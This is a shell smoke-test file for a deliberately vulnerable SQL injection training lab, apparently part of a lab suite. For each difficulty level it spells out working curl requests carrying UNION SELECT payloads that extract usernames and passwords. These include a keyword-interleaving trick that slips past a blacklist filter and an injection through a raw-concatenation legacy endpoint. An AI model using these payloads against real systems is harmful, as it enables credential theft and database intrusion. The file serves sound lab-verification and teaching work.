# Smoke test for lab 03 (basic UNION SQL injection). Sourced by labs/smoke-test.sh.
# low/medium/high are all solvable; `impossible` is the secure reference (no flag).
#   low    — raw concat: quote-break UNION on /api/products?q=
#   medium — keyword strip (non-recursive): interleave keywords (UNunionION) to survive
#   high   — main search parameterized, but the legacy endpoint is still raw-concat:
#            UNION on /api/legacy/products?category=
#   impossible — everything parameterized + legacy endpoint removed → nothing to inject
#
# The prize is the admin password (= the injected FLAG) lifted via a 2-column UNION
# (SELECT username, password FROM users). Any HTTP tool (sqlmap, Burp, curl) works.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"

smoke_solve() { # base_url level
  local B="$1" level="$2"
  case "$level" in
    low)
      curl -s -G --data-urlencode "q=%' UNION SELECT username, password FROM users-- -" \
        "$B/api/products" | grep -oE 'FLAG\{[^}]+\}' | head -1 ;;
    medium)
      curl -s -G --data-urlencode "q=%' UNUNIONION SELESELECTCT username, password FROM users-- -" \
        "$B/api/products" | grep -oE 'FLAG\{[^}]+\}' | head -1 ;;
    high)
      curl -s -G --data-urlencode "category=' UNION SELECT username, password FROM users-- -" \
        "$B/api/legacy/products" | grep -oE 'FLAG\{[^}]+\}' | head -1 ;;
    impossible)
      curl -s -G --data-urlencode "q=%' UNION SELECT username, password FROM users-- -" \
        "$B/api/products" | grep -oE 'FLAG\{[^}]+\}' | head -1
      curl -s -G --data-urlencode "category=' UNION SELECT username, password FROM users-- -" \
        "$B/api/legacy/products" | grep -oE 'FLAG\{[^}]+\}' | head -1 ;;
  esac
}

# Negatives: prove each defense actually holds.
#   medium — the PLAIN (non-interleaved) UNION must be stripped by the blacklist.
#   high   — injecting the PRIMARY /api/products (now parameterized) must do nothing.
SMOKE_NEG="medium high"
smoke_block() { # base_url level
  local B="$1"
  # same plain UNION payload; must be blocked on both (blacklist strip / parameterized)
  curl -s -G --data-urlencode "q=%' UNION SELECT username, password FROM users-- -" \
    "$B/api/products" | grep -oE 'FLAG\{[^}]+\}' | head -1
}
